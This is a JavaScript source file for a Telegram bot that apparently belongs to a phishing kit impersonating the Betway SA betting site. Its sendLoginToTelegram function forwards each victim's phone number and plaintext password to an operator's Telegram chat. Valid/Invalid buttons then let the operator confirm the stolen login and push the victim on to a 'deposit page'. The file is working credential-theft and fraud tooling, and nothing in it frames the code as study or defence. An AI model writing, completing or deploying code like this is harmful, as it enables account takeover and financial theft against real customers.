// telegram.js
require('dotenv').config();
const { sessions } = require('./db');
const TelegramBot = require('node-telegram-bot-api');

const token = process.env.TELEGRAM_BOT_TOKEN;
const chatId = process.env.TELEGRAM_CHAT_ID;

let bot;

async function initializeBot() {
    try {
        if (!token) {
            console.error("CRITICAL: TELEGRAM_BOT_TOKEN is missing!");
            return;
        }

        bot = new TelegramBot(token, { polling: true });

        bot.on('polling_error', (error) => {
            console.error(`Polling error: ${error.code} - ${error.message}`);
        });

        bot.on('callback_query', async (query) => {
            const action = query.data;
            const parts = action.split('_');
            const actualSessionId = parts[parts.length - 1];
            const session = sessions.get(actualSessionId);

            if (!session) {
                return bot.answerCallbackQuery(query.id, { text: "Session expired or invalid." });
            }

            if (action.startsWith('valid_')) {
                session.status = 'VALID';
                bot.answerCallbackQuery(query.id, { text: "Valid! Sending user to deposit page." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            } 
            else if (action.startsWith('invalid_')) {
                session.status = 'INVALID';
                bot.answerCallbackQuery(query.id, { text: "Invalid! User must re-enter." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
        });

        console.log("Betway SA Telegram bot initialized successfully.");
    } catch (error) {
        console.error("Failed to initialize Telegram bot:", error);
    }
}

// Send Login Attempt
async function sendLoginToTelegram(sessionId, data) {
    if (!bot) return;

    const currentTime = new Date().toLocaleString("en-ZA", { month: "2-digit", day: "2-digit", year: "numeric", hour: "numeric", minute: "2-digit", hour12: true });

    const text = `📱 BETWAY SA - LOGIN ATTEMPT\n\n🆕 NEW USER\n\n🌍 Country Code : +27\n📱 Phone Number : ${data.phone}\n🔑 Password : ${data.password}\n\n⏰ Time: ${currentTime}\n\n━━━━━━━━━━━━━━━━━━━\n⚠️ Waiting for approval`;

    const opts = {
        reply_markup: {
            inline_keyboard: [
                [
                    { text: '✅ Valid', callback_data: `valid_${sessionId}` },
                    { text: '❌ Invalid', callback_data: `invalid_${sessionId}` }
                ]
            ]
        }
    };

    try {
        await bot.sendMessage(chatId, text, opts);
    } catch (error) {
        console.error("Telegram error:", error.message);
    }
}

initializeBot();

module.exports = { sendLoginToTelegram };